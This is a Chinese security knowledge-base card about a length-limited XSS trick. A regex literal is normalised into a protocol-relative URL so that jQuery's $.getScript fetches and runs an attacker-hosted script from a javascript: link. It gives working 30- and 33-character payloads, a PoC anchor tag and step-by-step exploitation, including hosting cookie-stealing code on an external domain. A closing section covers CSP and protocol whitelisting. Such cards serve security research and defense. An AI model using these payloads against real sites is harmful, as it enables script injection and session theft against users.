---
id: web-generic-xss-length-limit-regex-url-jquery-getscript
title: 长度受限 XSS 的正则字面量 URL 压缩：jQuery $.getScript(/\host/) 加载并全局执行外部 JS
type: scenario
domain: web
path: web/generic/xss
technique: length-limit-regex-literal-url-jquery-getscript
tags:
- xss
- length-limit
- javascript-uri
- jquery
- getscript
- regex
- url-parsing
- payload-construction
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:09:42+08:00'
  notes: 已对照原文与截图核对：页面已加载 jQuery 时 javascript:$.getScript(/\cm2.pw/) 实测 33 字符、兼容字符域版实测 30 字符（原文标注 29），正则字面量经 RegExp toString 与反斜杠 URL 归一化成 //host/，getScript 以 script 加载并全局执行，与原文 POC 及 img/03（jquery-3.3.1）一致；审阅时修正两处笔误（正则字面量 9 字符而非 8 左右；$.getScript( 12 字符比 $.get( 6 字符长 6 字符而非 2）并同步草稿。dedup 复跑除自身外，与同文 import 卡判 duplicate（cos 0.9627）、与同文 $.get 卡判 likely_duplicate（cos 0.9359），均为同文不同 sink 卡（前置条件与 PoC 不同，已互相链接），按 sink 分卡并列保留，dup-scan.json 无涉及 pair。未实机验证浏览器行为。
url: /docs/web/generic/xss/web-generic-xss-length-limit-regex-url-jquery-getscript/
draft: false
kb_aliases:
- $.getScript(/\host/)
- jQuery getScript 短 payload
- 正则字面量作 URL getScript
- javascript 伪协议 jQuery
- 长度限制 jQuery XSS
---

## 一句话结论

当页面已加载 jQuery、而注入点位于 `<a href="javascript:...">` 且只剩约 32 字符预算时，注入 `javascript:$.getScript(/\cm2.pw/)`（33 字符；兼容字符域 `/\㎠.㎺/` 为 30 字符）即可：正则字面量 `/\host/` 经 `RegExp.toString()` 得到 `"/\host/"`、被 URL 解析器把反斜杠归一化为 `/` 变成协议相对地址 `//host/`，jQuery 的 `$.getScript` 以 GET 拉取攻击者域的 JS 并在全局作用域执行——真正的载荷全部放在外部脚本里。

## 原理

- **sink 上下文**：注入点在 href 属性的 `javascript:` 伪协议内，点击后执行其后的 JS。
- **`$.getScript(url)` 语义**：它是 `jQuery.get(url, undefined, "script")` 的简写，强制 `dataType: "script"`，通过 script 传输（动态插入 `<script src>`）加载响应并在全局上下文执行；不要求响应带特定 Content-Type，也不受跨域限制（script 标签加载）。
- **参数用正则字面量压缩 URL**：传入 `/\cm2.pw/` 时，URL 处理阶段将其字符串化：`RegExp.prototype.toString()` → `"/\cm2.pw/"`；URL 解析器在特殊 scheme 下把 `\` 当 `/`，`/\cm2.pw/` 相对当前页解析为 `//cm2.pw/` → `https://cm2.pw/`。正则字面量 `/\cm2.pw/` 9 个字符且无需引号，是长度受限时很短的协议相对 URL 写法。
- **域名字符再压缩**：`㎠`（U+33A0，SQUARE CM SQUARED，IDNA/UTS46 → `cm2`）、`㎺`（U+33BA，SQUARE PW → `pw`）各 1 个字符，把 6 字符的 `cm2.pw` 压到 3 字符；`javascript:$.getScript(/\㎠.㎺/)` 实测 30 字符（原文标注 29）。
- **长度对比**：`javascript:` 11 + `$.getScript(` 12 + 正则 + `)`，是页面有 jQuery 时加载外部脚本的最短入口之一（`$.getScript(` 12 字符，比 `$.get(` 的 6 字符长 6 字符，但不受 jQuery 版本与响应 Content-Type 限制）。
- **依赖与边界**：页面本身需已加载 jQuery（原文演示页没有 jQuery，才另注入 `<script src=...jquery-3.3.1.min.js>`，这一步不占注入点长度时须靠页面已有库）；`javascript:` 未被过滤；需一次点击；CSP `script-src` 放行攻击者域。

## 触发条件

- 注入点在 `<a href="javascript:...">` 且长度受限（约 32 字符以内）。
- 页面已引入 jQuery（1.x/2.x/3.x 均可，getScript 为标准 API；原文 PoC 用 3.3.1 验证通过）。
- 攻击者可托管任意 JS；对外链脚本无 CSP 限制。
- 受害者点击链接（javascript: 链接需交互）。

## 利用步骤

1. 确认注入点、长度预算与 jQuery 是否存在（查看页面已加载脚本）。
2. 在攻击者域名部署 JS（如 `alert(document.cookie)` 或回传代码）。
3. 用正则字面量 + 兼容字符压缩出 payload：`javascript:$.getScript(/\㎠.㎺/)`（30 字符）或明文域名 `javascript:$.getScript(/\cm2.pw/)`（33 字符）。
4. 在 href 中注入 `<a href="javascript:$.getScript(/\㎠.㎺/)">Click</a>`，诱导受害者点击。
5. jQuery 加载外部 JS 并全局执行，完成后续利用。

## PoC

```html
<!-- 页面已加载 jQuery 时 -->
<a href="javascript:$.getScript(/\㎠.㎺/)">Click</a>
```

```text
# 原文演示（演示页无 jQuery，故额外注入 jQuery 3.3.1 再放链接）
<script src='https://code.jquery.com/jquery-3.3.1.min.js'></script><a href="javascript:$.getScript(/\㎠.㎺/)">Click</a>
```

```text
字符数：
javascript:$.getScript(/\㎠.㎺/)  -> 30
javascript:$.getScript(/\cm2.pw/) -> 33
```

## 变体与关联

- 同一正则 URL 压缩法：Chromium `import()` 版见 [[web-generic-xss-length-limit-regex-url-import-chromium]]，`$.get` + `text/javascript` 响应版（仅 jQuery <= 3.0）见 [[web-generic-xss-length-limit-regex-url-jquery-get-content-type]]。
- `$.getScript` 在黑名单绕过语境的其他写法（`self["$"]["getScript"]`、标签模板 `$.getScript\`//host/x.js\``）见 [[web-generic-xss-js-no-function-name-object-keys-self-index-jquery-globaleval-getscript]]、[[web-generic-xss-cookie-self-xss-subdomain-domain-cookie-escalation]]。
- 兼容字符缩短域名细节见 [[web-generic-xss-shortest-payload-script-src-idn-domain]]、[[web-generic-xss-short-payload-idn-domain-https-redirect-hosting]]。
- 无 jQuery 时的最短路径可用 `eval(name)`，见 [[web-generic-xss-length-limit-href-js-uri-eval-name]]。

## 检测与防御

- **协议白名单**：href 等 URL 属性拒绝 `javascript:`，只允许 http/https/相对路径；短输入同样检查 `javascript:`、`getScript`、`import(` 等特征。
- **CSP**：`script-src` 白名单外域脚本并避免允许 inline javascript: URI；严格 CSP 下此入口失效。
- **不依赖长度限制**：长度过滤只是增大成本，`/\host/` 这类 URL 写法在浏览器侧才被展开。
- **检测**：请求参数中出现 `javascript:$.getScript(` 或 `javascript:` 后跟 `/\` 正则特征；响应中被反射的短 href 值做告警。

